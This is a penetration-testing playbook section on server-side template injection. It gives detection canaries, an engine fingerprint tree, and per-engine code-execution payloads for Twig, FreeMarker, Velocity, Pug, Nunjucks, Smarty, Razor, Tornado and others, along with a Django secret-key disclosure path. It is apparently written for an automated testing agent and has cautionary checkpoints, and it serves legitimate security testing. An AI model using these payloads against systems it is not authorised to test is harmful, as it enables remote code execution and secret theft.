# 03 — Server-side template injection

## Detect (safe) — `bin/ssti-probe`
Unique arithmetic canaries (`{{1847*593}}` → `1095271`), engine fingerprint, engine error signatures.
Also test where the input is RENDERED LATER: email subject/body previews, PDF/invoice templates, profile names shown
in notifications, error pages, "customize message" fields. Submit the canary, then trigger the render
(send test email to YOUR inbox, export the PDF, view the notification) and look for the product.
Blind SSTI: no output anywhere → time (`{{range(...)}}` loops are DoS-ish: DON'T) → use an OOB DNS lookup instead.

## Fingerprint tree
```
{{7*7}}=49 ─┬─ {{7*'7'}} = 7777777 → Jinja2 / Nunjucks (Python / Node)
            └─ {{7*'7'}} = 49      → Twig (PHP)
${7*7}=49  ─┬─ ${"z".join("ab")} = azb → Mako (Python)
            ├─ ${"a"?upper_case} = A    → FreeMarker (Java)
            └─ else → JSP/Spring EL, Groovy, JS template literal (eval!), Velocity ($x)
<%= 7*7 %>=49 → ERB (Ruby) if "a".upcase works, else EJS (Node)
#{7*7}=49 → Ruby string interpolation, Slim, Pug (#{}), JSF EL
*{7*7} / [[${7*7}]] → Thymeleaf (Java, Spring)       @(7*7) → Razor (.NET)
{7*7} → Smarty (PHP)    {{=7*7}} → doT.js    ${{7*7}} → Jinja-like / Angular-in-server
```

## Engine notes (what proves RCE without harm)
After detection, the PROOF step is: evaluate a harmless function that shows code execution class, NOT a shell
command — e.g. read a config object, call a method that only exists with code-exec reach. Then checkpoint (08)
before any OS-command proof. Know the canonical paths so you can explain impact:
- **Jinja2**: `{{config}}`, `{{self.__init__.__globals__}}` → `os.popen` reachable via `cycler/joiner/namespace.__init__.__globals__.os`.
  Sandbox (`SandboxedEnvironment`): look for `|attr` bypasses, format-string escapes.
- **Twig**: `{{_self.env}}` (Twig 1), `filter('system')`/`map('system')` callbacks (Twig ≥1.41/2/3): `{{['id']|filter('system')}}`.
- **FreeMarker**: `<#assign ex="freemarker.template.utility.Execute"?new()>` — blocked if `new_builtin_class_resolver` is safe;
  `?api` exposure, `${object?api.class.protectionDomain...}`.
- **Velocity**: `$class.inspect(...)`, `#set($x=$e.getClass().forName('java.lang.Runtime'))`.
- **Thymeleaf**: SpEL inside `__${...}__::.x` preprocessing (view-name injection when the return value is user-controlled).
- **Mako**: `${self.module.cache.util.os}`, `<% import os %>`.
- **ERB**: `<%= `cmd` %>`, `<%= IO.popen(...) %>`. **EJS**: `outputFunctionName`/`escapeFunction` option pollution (EJS < 3.1.10).
- **Handlebars** (Node): `{{#with "s" as |string|}}` constructor chain (old versions), prototype access is disabled in ≥4.6.
- **Pug**: `#{global.process.mainModule.require('child_process')...}`. **Nunjucks**: `range.constructor("return global.process...")()`.
- **Smarty**: `{system('id')}` (old), `{Smarty_Internal_Write_File::writeFile(...)}` — never write files.
- **Razor**: `@System.Diagnostics.Process.Start(...)`. **Tornado**: `{% import os %}{{os.popen(...)}}`.
- **Django templates**: no code exec usually → impact = info disclosure (`{{settings.SECRET_KEY}}` — report, don't use it).

## Not SSTI (false positives)
- Client-side AngularJS/Vue evaluation (`{{7*7}}` rendered in the BROWSER) = CSTI → XSS (hand off to xss-agent).
  Check: is `49` in the RAW HTTP response? Server-side only if yes.
- Calculators/search that legitimately compute math. Check the canary inside text that shouldn't be computed.
